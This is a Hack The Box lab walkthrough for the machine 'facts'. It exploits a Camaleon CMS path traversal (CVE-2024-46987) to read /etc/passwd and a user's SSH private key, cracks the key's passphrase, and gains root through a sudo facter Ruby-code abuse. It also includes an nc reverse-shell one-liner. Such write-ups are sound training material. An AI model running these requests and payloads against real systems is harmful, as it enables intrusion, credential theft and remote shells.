#HTB #lab #Linux #Level-Easy #CVE-2024-46987 #LFI #facter #T1005 #T1083 #T1548 #T1190 #T1110 #T1098 #T1059

Path Traversal → Key Leak → Passphrase Crack → Sudo GTFOBins

# Port scan

```bash
nmap -p- --min-rate 5000 -Pn facts.htb
nmap -p22,80 -sCV -oN nmap.txt facts.htb
```


**Results**:

- 22/tcp open  ssh     OpenSSH 9.x (protocol 2.0)
 - 80/tcp  open  http    Apache httpd (Camaleon CMS running on Ruby on Rails)

The web application on port 80 is running Camaleon CMS (identified by paths such as /assets/themes/camaleon_first/).

### Initial Foothold: CVE-2024-46987 - Path Traversal in Camaleon CMS

**Vulnerability**: CVE-2024-46987 (CVSS v3.1: 7.5 High) **CWE**: CWE-22 (Improper Limitation of a Pathname to a Restricted Directory - Path Traversal) **Description**: The /admin/media/download_private_file endpoint in the MediaController fails to properly sanitize the file parameter, allowing path traversal (../) to read arbitrary files from the server's filesystem (as long as the web user has read permissions).

- GitHub Advisory: GHSA-cp65-5m9r-vc2c
- NVD: CVE-2024-46987
- GitHub Security Lab: GHSL-2024-183 **MITRE ATT&CK**: T1005 (Data from Local System), T1083 (File and Directory Discovery)

Authentication is required (regular user in Camaleon CMS). Created a test user (e.g. test:test123) and registered/logged in.

Captured a private file download request with Burp Suite and modified the file parameter:

```HTTP
GET /admin/media/download_private_file?file=../../../../../../etc/passwd HTTP/1.1
Host: facts.htb
```

Response: full contents of /etc/passwd (Information Disclosure).

**Users found**:

- william:x:1000:1000:William:/home/william:/bin/bash
- trivia:x:1001:1001:Trivia:/home/trivia:/bin/bash

**Next step exploitation**: Read trivia's SSH private key (likely due to loose home directory permissions):

```HTTP
GET /admin/media/download_private_file?file=../../../../../../home/trivia/.ssh/id_ed25519 HTTP/1.1
Host: facts.htb
...
```

Obtained the Ed25519 private key (PEM/OpenSSH format).

### User Access: trivia (User flag path)

Extract passphrase hash from the key:

```bash
ssh2john id_ed25519 > key.hash
```

Crack with John the Ripper + rockyou:

```bash
john --wordlist=/usr/share/wordlists/rockyou.txt key.hash
```

Connect via SSH:

```bash
chmod 600 id_ed25519
ssh -i id_ed25519 trivia@facts.htb
```

Successfully logged in as trivia. No user.txt in /home/trivia (this is a low-privilege user, not the main one). Checked sudo permissions:

```bash
sudo -l
User trivia may run the following commands on facts:
    (ALL) NOPASSWD: /usr/bin/facter
```

### Privilege Escalation to root: GTFOBins - facter

**Binary**: /usr/bin/facter (Puppet Facter, Ruby-based) **Technique**: GTFOBins entry for facter **Abused feature**: Loads and executes arbitrary Ruby code from a custom directory via FACTERLIB environment variable or --custom-dir flag **Condition**: Run with sudo → does not drop privileges, executes code as root **Reference**: [https://gtfobins.github.io/gtfobins/facter/](https://gtfobins.github.io/gtfobins/facter/) **MITRE ATT&CK**: T1059.006 (Command and Scripting Interpreter: Ruby), T1548 (Abuse Elevation Control Mechanism)

Exploitation:

```bash
mkdir /tmp/myfacts
cd /tmp/myfacts

# Create a malicious custom fact (first alphabetically gets loaded)
echo 'exec "/bin/bash"' > a.rb
```

Execute:

```bash
sudo FACTERLIB=/tmp/myfacts /usr/bin/facter
# Alternative syntax:
# sudo /usr/bin/facter --custom-dir=/tmp/myfacts dummy
```

Obtained an immediate **root shell**.

### Flags

- **User flag** (william): /home/william/user.txt (read as root or after pivoting to william if required, but directly accessible as root in this path)
- **Root flag**: /root/root.txt

**Alternative reverse shell** (if preferred):

```bash
# In a.rb
system("rm -f /tmp/f;mkfifo /tmp/f;cat /tmp/f | /bin/sh -i 2>&1 | nc 10.10.14.XX 4444 >/tmp/f")
```

### Summary ATT&CK Techniques

- T1190: Exploit Public-Facing Application (CVE-2024-46987)
- T1005: Data from Local System (/etc/passwd, SSH private key)
- T1110.002: Password Cracking (john + rockyou)
- T1098.004: SSH Authorized Keys (private key abuse)
- T1548.003: Sudo Abuse (facter sudoers entry)
- T1059.006: Ruby Code Execution (via custom fact)